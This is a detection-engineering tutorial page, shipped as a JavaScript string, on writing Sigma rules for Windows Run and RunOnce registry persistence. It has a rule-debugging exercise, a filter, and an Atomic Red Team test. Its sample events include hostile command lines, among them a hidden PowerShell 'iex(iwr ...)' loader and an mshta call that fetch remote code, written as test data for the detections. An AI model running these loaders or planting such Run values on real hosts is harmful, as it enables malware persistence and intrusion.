var e=`---
icon: hunt
title: Run keys
description: Catch Run and RunOnce values that start a program from a user-writable folder or a script host.
badges: ["registry_set", "T1547.001", "filters"]
attack: ["T1547.001"]
---

> [!TIP] Page summary
> - Match \`\\CurrentVersion\\Run\` without a trailing backslash, so one value covers \`Run\`, \`RunOnce\` and \`RunOnceEx\`.
> - Alert when the value's data points at a user-writable folder or a script host.
> - Exclude named software in a [filter file](/docs/filtering) that checks the writing process, the value name and the data together.

## Logs to collect

<LogsToCollect />

## Registry events for Run keys

To find out what will start at the next logon, look for Sysmon event 13 (\`registry_set\` in Sigma). It records each write to a Run or RunOnce key. A user can set up persistence this way without administrator rights by writing to their own keys.

A Run value starts its program at every logon. Windows deletes a RunOnce value before starting its program once. Both types of key exist under \`HKCU\` and \`HKLM\`.

Look for the full key and value name in \`TargetObject\`. Compare the command line in \`Details\` with the process that wrote it in \`Image\`.

| Field | Example |
| --- | --- |
| \`TargetObject\` | \`HKU\\S-1-5-21-1004336348-1177238915-682003330-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveSync\` |
| \`Details\` | \`C:\\Users\\alice\\AppData\\Roaming\\odsync\\odsync.exe\` |
| \`Image\` | \`C:\\Users\\alice\\Downloads\\invoice.exe\` |

<Screenshot src="/images/docs/run-keys/hkcu-run.png" alt="Registry Editor on HKEY_CURRENT_USER Software Microsoft Windows CurrentVersion Run with OneDrive, OneDriveSync and Spotify values, all pointing into AppData" caption="All three values point into AppData, as OneDrive and Spotify install per user. The OneDriveSync value (1) borrows a familiar name and starts odsync.exe from its own folder under Roaming (2), so you need the writing process to tell it apart, which the filter further down does." />

Desktop apps register Run values all day, so the rule has to look at where the value points. Properly installed software goes in \`C:\\Program Files\`, which needs administrator rights to write. A Run value that starts something from \`AppData\`, \`Temp\`, \`C:\\Users\\Public\` or \`ProgramData\`, or that hands a script to \`powershell\`, \`mshta\`, \`wscript\` or \`rundll32\`, is what SigmaHQ's [Run key image folder rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_susp_run_key_img_folder.yml) and [PowerShell in Run keys rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_powershell_in_run_keys.yml) look for.

## Common rule failures

The rule combines those checks in three selections. One identifies the key and two inspect the value's data. One character is wrong. Which events does the rule miss?

\`\`\`sigma live exercise targets="splunk,esql@ecs_windows,kusto@microsoft_xdr" focus="6-7"
title: Run key points at a user folder or script host
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains: '\\CurrentVersion\\Run\\'
  selection_path:
    Details|contains:
      - '\\AppData\\'
      - '\\Temp\\'
      - '\\Users\\Public\\'
      - '\\ProgramData\\'
  selection_host:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'wscript'
      - 'rundll32'
  condition: selection_key and (selection_path or selection_host)
level: high
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "A dropper registers a payload in AppData under the user's Run key", "EventType": "SetValue", "Image": "C:\\\\Users\\\\alice\\\\Downloads\\\\invoice.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\OneDriveSync", "Details": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\odsync\\\\odsync.exe"},
  {"_expect": true, "_note": "An attacker sets a machine-wide RunOnce value that runs a remote HTA with mshta", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\RunOnce\\\\Setup", "Details": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "An attacker stores a hidden PowerShell loader in the user's RunOnce key", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\RunOnce\\\\Update", "Details": "powershell.exe -w hidden -nop -c iex(iwr http://203.0.113.7/s.ps1)"},
  {"_expect": true, "_note": "An attacker runs a VBScript from the Public folder through wscript at every logon", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\Telemetry", "Details": "wscript.exe C:\\\\Users\\\\Public\\\\tm.vbs"},
  {"_expect": false, "_note": "The Contoso agent installer registers its tray app from Program Files", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\msiexec.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\ContosoAgent", "Details": "\\"C:\\\\Program Files\\\\Contoso\\\\Agent\\\\tray.exe\\""}
]
\`\`\`

Two of the four attacks get through. Before reading on, try to find the one character in \`selection_key\` that lets them past.

## Matching every Run variant

> [!SUCCESS]- Show the answer
> The culprit is the trailing backslash in \`\\CurrentVersion\\Run\\\`. It requires a separator straight after \`Run\`, so a path like \`RunOnce\\Setup\` doesn't match. SigmaHQ writes \`\\CurrentVersion\\Run\` with no backslash, and a comment in its PowerShell rule points out that the shorter value covers \`RunOnce\` and \`RunOnceEx\` too.
>
> The backslash causes a worse problem on the \`kusto@microsoft_xdr\` tab, where the broken rule matches nothing at all. Defender keeps the value name in a separate \`RegistryValueName\` column, so the pipeline rewrites the value to \`RegistryKey endswith "\\CurrentVersion\\Run*"\`, and Kusto's \`endswith\` treats the \`*\` as a literal character. Without the backslash the pipeline writes \`RegistryKey contains "\\CurrentVersion\\Run"\`, which works. If you run Defender, grep your registry rules for a \`contains\` value that ends in \`\\'\`.
>
> The fixed rule also picks up two things SigmaHQ lists. One is the Group Policy key \`Policies\\Explorer\\Run\`, and the other is the unexpanded \`%AppData%\` and \`%Temp%\` forms, because \`REG_EXPAND_SZ\` values are stored before expansion. The 32-bit \`WOW6432Node\` view needs nothing extra, since it already matches the first \`TargetObject\` value.

\`\`\`sigma live focus="7-10,17-18"
title: Run key points at a user folder or script host
id: 0f6c2a8e-3b5d-4e71-9a24-6d8c1e5b7f30
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains:
      - '\\CurrentVersion\\Run'
      - '\\CurrentVersion\\Policies\\Explorer\\Run'
  selection_path:
    Details|contains:
      - '\\AppData\\'
      - '\\Temp\\'
      - '\\Users\\Public\\'
      - '\\ProgramData\\'
      - '%AppData%'
      - '%Temp%'
  selection_host:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'wscript'
      - 'rundll32'
  condition: selection_key and (selection_path or selection_host)
level: high
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "A dropper registers a payload in AppData under the user's Run key", "EventType": "SetValue", "Image": "C:\\\\Users\\\\alice\\\\Downloads\\\\invoice.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\OneDriveSync", "Details": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\odsync\\\\odsync.exe"},
  {"_expect": true, "_note": "An attacker sets a machine-wide RunOnce value that runs a remote HTA with mshta", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\RunOnce\\\\Setup", "Details": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "An attacker stores a hidden PowerShell loader in the user's RunOnce key", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\RunOnce\\\\Update", "Details": "powershell.exe -w hidden -nop -c iex(iwr http://203.0.113.7/s.ps1)"},
  {"_expect": true, "_note": "An attacker stores an unexpanded AppData path so the folder name never appears", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\Helper", "Details": "%AppData%\\\\hlp\\\\hlp.exe"},
  {"_expect": false, "_note": "The Contoso agent installer registers its tray app from Program Files", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\msiexec.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\ContosoAgent", "Details": "\\"C:\\\\Program Files\\\\Contoso\\\\Agent\\\\tray.exe\\""},
  {"_expect": false, "_note": "Spotify, installed per user, registers itself to start minimised at logon", "EventType": "SetValue", "Image": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\Spotify\\\\Spotify.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\Spotify", "Details": "\\"C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\Spotify\\\\Spotify.exe\\" --autostart --minimized"},
  {"_expect": true, "_note": "A dropper names its Run value Spotify to blend in with the real one", "EventType": "SetValue", "Image": "C:\\\\Users\\\\alice\\\\Downloads\\\\invoice.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\Spotify", "Details": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\odsync\\\\odsync.exe"}
]
\`\`\`
\`\`\`yaml filter focus="8-11"
title: Per-user Spotify autostart
logsource:
  product: windows
  category: registry_set
filter:
  rules:
    - 0f6c2a8e-3b5d-4e71-9a24-6d8c1e5b7f30 # Run key points at a user folder or script host
  selection:
    Image|endswith: '\\AppData\\Roaming\\Spotify\\Spotify.exe'
    TargetObject|endswith: '\\CurrentVersion\\Run\\Spotify'
    Details|endswith: 'Spotify.exe" --autostart --minimized'
  condition: not selection
\`\`\`

A dropper borrowing the Spotify value name still alerts, because the filter requires the writer, the value name and the data to agree. It copies SigmaHQ's \`filter_optional_spotify\` and isn't airtight, because every path in it is user-writable, and a payload saved as \`AppData\\Roaming\\Spotify\\Spotify.exe\` would pass. This trade is acceptable for a rule at high severity, as long as every per-user filter stays as tight as this one and each is reviewed when the vendor ships a machine-wide installer.

A cleanup of \`HKCU\` leaves an operator's other autostart entries in place, such as [scheduled tasks](/docs/deeper/scheduled-tasks), [BITS jobs](/docs/deeper/bits-jobs) with a notify command and [WMI event subscriptions](/docs/deeper/wmi-subscriptions). When you find a malicious Run value, check all three on the same host.

## RunOnce prefixes and Safe Mode

A \`RunOnce\` value name that starts with an asterisk also runs in Safe Mode, according to Microsoft's documentation for the keys. Windows skips the other Run and RunOnce values there. Ransomware that reboots into Safe Mode to get away from the endpoint detection and response (EDR) agent uses this, and ATT&CK lists AvosLocker running itself from \`RunOnce\` this way. The other documented prefix, \`!\`, keeps the value until its command has finished, so a payload that fails gets another try at the next start.

Alert on any \`RunOnce\` value name that starts with \`*\`, at \`high\` and with no filter. In Sigma \`*\` is a wildcard, so a literal backslash and asterisk are written \`\\\\\\*\`. \`'\\RunOnce\\\\*'\` keeps the wildcard and matches every \`RunOnce\` write, while \`'\\RunOnce\\*'\` drops the backslash separator and misses the value. Pair it with SigmaHQ's [bcdedit tampering rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_bcdedit_susp_execution.yml), which matches \`safeboot\` on the \`bcdedit\` command line.

\`\`\`sigma live
title: RunOnce value forced to run in Safe Mode
logsource:
  product: windows
  category: registry_set
detection:
  selection:
    TargetObject|contains: '\\CurrentVersion\\RunOnce\\\\\\*'
  condition: selection
level: high
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "Ransomware registers itself to run after the reboot into Safe Mode", "EventType": "SetValue", "Image": "C:\\\\Users\\\\Public\\\\svc.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\RunOnce\\\\*SafeSvc", "Details": "C:\\\\Users\\\\Public\\\\svc.exe"},
  {"_expect": false, "_note": "An installer finishes its setup at the next logon", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\msiexec.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\RunOnce\\\\ContosoSetup", "Details": "\\"C:\\\\Program Files\\\\Contoso\\\\setup.exe\\" /finish"},
  {"_expect": false, "_note": "An installer keeps its value until the command succeeds", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\msiexec.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\RunOnce\\\\!ContosoCleanup", "Details": "\\"C:\\\\Program Files\\\\Contoso\\\\cleanup.exe\\""}
]
\`\`\`

## Testing with Atomic Red Team

Give the [Atomic Red Team test](/docs/detection-as-code/deployment#run-one-atomic-by-hand) a path under \`C:\\Users\\Public\` and the fixed rule should alert. By default its Run value points at \`C:\\Path\\AtomicRedTeam.exe\`, which the rule ignores because that isn't a user folder. The file doesn't have to exist.

\`\`\`powershell
$guid = 'e55be3fd-3521-4610-9d1a-e210e42dcf05'
$run = @{ command_to_execute = 'C:\\Users\\Public\\AtomicRedTeam.exe' }
Invoke-AtomicTest T1547.001 -TestGuids $guid -InputArgs $run
Invoke-AtomicTest T1547.001 -TestGuids $guid -Cleanup
\`\`\`

## Recordings in Labs

<LabsRecordings tests="T1547.001-1 T1547.001-2 T1547.001-3" />

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [Suspicious Run Key from Download](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_event/registry_event_susp_download_run_key.yml) | SigmaHQ/sigma | Keys on the writer instead of the data: a Run value set by a process in \`Downloads\` or an Outlook attachment folder |
| [Direct Autorun Keys Modification](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_reg_direct_asep_registry_keys_modification.yml) | SigmaHQ/sigma | The \`reg add\` command line, for hosts without Sysmon registry events, plus Winlogon \`Userinit\` and \`Shell\` |
| [Registry Persistence via Explorer Run Key](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_susp_reg_persist_explorer_run.yml) | SigmaHQ/sigma | The Group Policy \`Policies\\Explorer\\Run\` key pointing at \`ProgramData\`, \`Temp\` or the Recycle Bin |
| [Wow6432Node CurrentVersion Autorun Keys Modification](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_asep_reg_keys_modification_wow6432node.yml) | SigmaHQ/sigma | Every write to the 32-bit Run keys, with a long list of vendor filters worth copying into your own filter files |
| [Register Wscript In Run Key](https://github.com/joesecurity/sigma-rules/blob/master/rules/registerwscriptinrunkey.yml) | joesecurity/sigma-rules | Sysmon event 13 with \`wscript.exe\` in the data, experimental and with no filters |

## References

- [SigmaHQ: New RUN Key Pointing to Suspicious Folder](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_susp_run_key_img_folder.yml)
- [SigmaHQ: Suspicious PowerShell In Registry Run Keys](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_powershell_in_run_keys.yml)
- [SigmaHQ: CurrentVersion Autorun Keys Modification](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_asep_reg_keys_modification_currentversion.yml)
- [SigmaHQ: Filters](https://sigmahq.io/docs/meta/filters.html)
- [ATT&CK T1547.001: Registry Run Keys / Startup Folder](https://attack.mitre.org/techniques/T1547/001/)
- [Microsoft: Run and RunOnce registry keys](https://github.com/MicrosoftDocs/win32/blob/docs/desktop-src/SetupApi/run-and-runonce-registry-keys.md)
- [JUMPSEC Labs: Running once, running twice, pwned](https://labs.jumpsec.com/running-once-running-twice-pwned-windows-registry-run-keys/)
- [Trend Micro: Ransomware Spotlight AvosLocker](https://www.trendmicro.com/vinfo/us/security/news/ransomware-spotlight/ransomware-spotlight-avoslocker)
`;export{e as default};
//# sourceMappingURL=run-keys-xuKIVOkY.js.map